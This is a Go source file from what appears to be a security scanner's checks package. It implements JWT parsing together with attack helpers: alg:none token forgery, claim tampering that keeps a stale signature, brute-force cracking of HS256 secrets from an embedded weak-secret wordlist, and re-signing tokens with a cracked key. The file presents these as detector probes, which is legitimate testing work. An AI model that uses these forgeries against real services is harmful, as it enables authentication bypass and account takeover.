package checks

import (
	"bufio"
	"crypto/hmac"
	"crypto/sha256"
	_ "embed"
	"encoding/base64"
	"encoding/json"
	"errors"
	"strings"
)

// This file contains a hand-rolled JWT codec plus forgery and HS256
// crack/sign helpers. It is intentionally NOT built on a validating JWT
// library: the detector must be able to emit deliberately-malformed tokens
// (alg:none, tampered claims with a stale signature, resigned-with-cracked-key)
// that a conformant library would refuse to produce. All functions here are
// pure: no network, no logging, no global state beyond the embedded wordlist.

//go:embed jwt_weak_secrets.txt
var weakSecretsFile string

// defaultWeakSecrets is the curated list of weak/default HMAC secrets parsed
// from the embedded jwt_weak_secrets.txt (one per line, blank and '#' comment
// lines skipped).
var defaultWeakSecrets = parseWeakSecrets(weakSecretsFile)

func parseWeakSecrets(contents string) []string {
	var out []string
	sc := bufio.NewScanner(strings.NewReader(contents))
	for sc.Scan() {
		line := strings.TrimRight(sc.Text(), "\r")
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	return out
}

// jwt is a parsed, mutable view of a JSON Web Token. The *Seg fields hold the
// original literal base64url segments (so signatures can be reproduced byte for
// byte), while header and payload hold the decoded JSON claim maps.
type jwt struct {
	headerSeg  string
	payloadSeg string
	sigSeg     string
	header     map[string]any
	payload    map[string]any
}

// b64urlEncode encodes b as unpadded base64url (RawURLEncoding).
func b64urlEncode(b []byte) string {
	return base64.RawURLEncoding.EncodeToString(b)
}

// b64urlDecode decodes an unpadded base64url string (RawURLEncoding).
func b64urlDecode(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(s)
}

// parseJWT splits token on '.', requires exactly three segments, and
// base64url-decodes the header and payload segments into JSON maps. It returns
// an error for a wrong segment count, non-base64url segments, or non-JSON
// header/payload.
func parseJWT(token string) (*jwt, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil, errors.New("jwt: token does not have exactly 3 segments")
	}
	headerBytes, err := b64urlDecode(parts[0])
	if err != nil {
		return nil, errors.New("jwt: header is not valid base64url")
	}
	payloadBytes, err := b64urlDecode(parts[1])
	if err != nil {
		return nil, errors.New("jwt: payload is not valid base64url")
	}
	var header map[string]any
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return nil, errors.New("jwt: header is not a JSON object")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return nil, errors.New("jwt: payload is not a JSON object")
	}
	return &jwt{
		headerSeg:  parts[0],
		payloadSeg: parts[1],
		sigSeg:     parts[2],
		header:     header,
		payload:    payload,
	}, nil
}

// IsJWT reports whether s looks like a JWT (three '.'-separated segments whose
// header decodes to a JSON object with an "alg" key). It is a one-line exported
// wrapper over the unexported isJWT so callers outside this package (the agent's
// test_jwt tool) can shape-test a credential before building a TokenLocation.
func IsJWT(s string) bool { return isJWT(s) }

// isJWT reports whether s looks like a JWT: three '.'-separated segments whose
// header segment decodes to a JSON object containing an "alg" key.
func isJWT(s string) bool {
	parts := strings.Split(s, ".")
	if len(parts) != 3 {
		return false
	}
	headerBytes, err := b64urlDecode(parts[0])
	if err != nil {
		return false
	}
	var header map[string]any
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return false
	}
	_, ok := header["alg"]
	return ok
}

// forgeAlgNone returns one token per alg-none spelling (none, None, NONE). Each
// token re-encodes the header with "alg" set to that spelling (preserving "typ"
// if present), keeps the original payload segment, and has an empty signature
// segment (the token ends with a trailing '.'). These probe servers that honor
// the "none" algorithm and accept unsigned tokens.
func (t *jwt) forgeAlgNone() []string {
	spellings := []string{"none", "None", "NONE"}
	out := make([]string, 0, len(spellings))
	for _, alg := range spellings {
		hdr := map[string]any{"alg": alg}
		if typ, ok := t.header["typ"]; ok {
			hdr["typ"] = typ
		}
		encHeader, _ := json.Marshal(hdr)
		headerSeg := b64urlEncode(encHeader)
		out = append(out, headerSeg+"."+t.payloadSeg+".")
	}
	return out
}

// forgeClaimKeepSig decodes the payload, applies edits, re-encodes the payload,
// and returns a token that keeps the ORIGINAL header and signature segments.
// The signature is therefore stale — this probes servers that fail to verify
// the signature against the (now tampered) payload.
func (t *jwt) forgeClaimKeepSig(edits map[string]any) (string, error) {
	payloadBytes, err := b64urlDecode(t.payloadSeg)
	if err != nil {
		return "", errors.New("jwt: payload is not valid base64url")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return "", errors.New("jwt: payload is not a JSON object")
	}
	for k, v := range edits {
		payload[k] = v
	}
	encPayload, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return t.headerSeg + "." + b64urlEncode(encPayload) + "." + t.sigSeg, nil
}

// crackHS256 brute-forces the HMAC secret from the supplied candidate list. It
// applies only when the header alg is HS256. A candidate matches when
// signHS256 over the original header/payload segments reproduces the original
// signature segment.
func (t *jwt) crackHS256(secrets []string) (secret string, ok bool) {
	if alg, _ := t.header["alg"].(string); alg != "HS256" {
		return "", false
	}
	for _, s := range secrets {
		if sigSegOf(signHS256(t.headerSeg, t.payloadSeg, s)) == t.sigSeg {
			return s, true
		}
	}
	return "", false
}

// forgeHS256Resign produces a new HS256 token signed with secret. If the
// original header already uses HS256, its header segment is reused verbatim;
// otherwise a fresh {"alg":"HS256","typ":"JWT"} header is crafted. The payload
// is the original claims with edits applied.
func (t *jwt) forgeHS256Resign(secret string, edits map[string]any) (string, error) {
	var headerSeg string
	if alg, _ := t.header["alg"].(string); alg == "HS256" {
		headerSeg = t.headerSeg
	} else {
		encHeader, err := json.Marshal(map[string]any{"alg": "HS256", "typ": "JWT"})
		if err != nil {
			return "", err
		}
		headerSeg = b64urlEncode(encHeader)
	}

	payloadBytes, err := b64urlDecode(t.payloadSeg)
	if err != nil {
		return "", errors.New("jwt: payload is not valid base64url")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return "", errors.New("jwt: payload is not a JSON object")
	}
	for k, v := range edits {
		payload[k] = v
	}
	encPayload, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return signHS256(headerSeg, b64urlEncode(encPayload), secret), nil
}

// signHS256 returns headerSeg.payloadSeg.sig where sig is the unpadded
// base64url of HMAC-SHA256(secret, headerSeg+"."+payloadSeg). The signing input
// is the literal segment strings, never a re-marshalled header, so the output
// is byte-for-byte reproducible.
func signHS256(headerSeg, payloadSeg, secret string) string {
	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write([]byte(headerSeg + "." + payloadSeg))
	sig := b64urlEncode(mac.Sum(nil))
	return headerSeg + "." + payloadSeg + "." + sig
}

// sigSegOf returns the signature (third) segment of a signed token.
func sigSegOf(token string) string {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return ""
	}
	return parts[2]
}
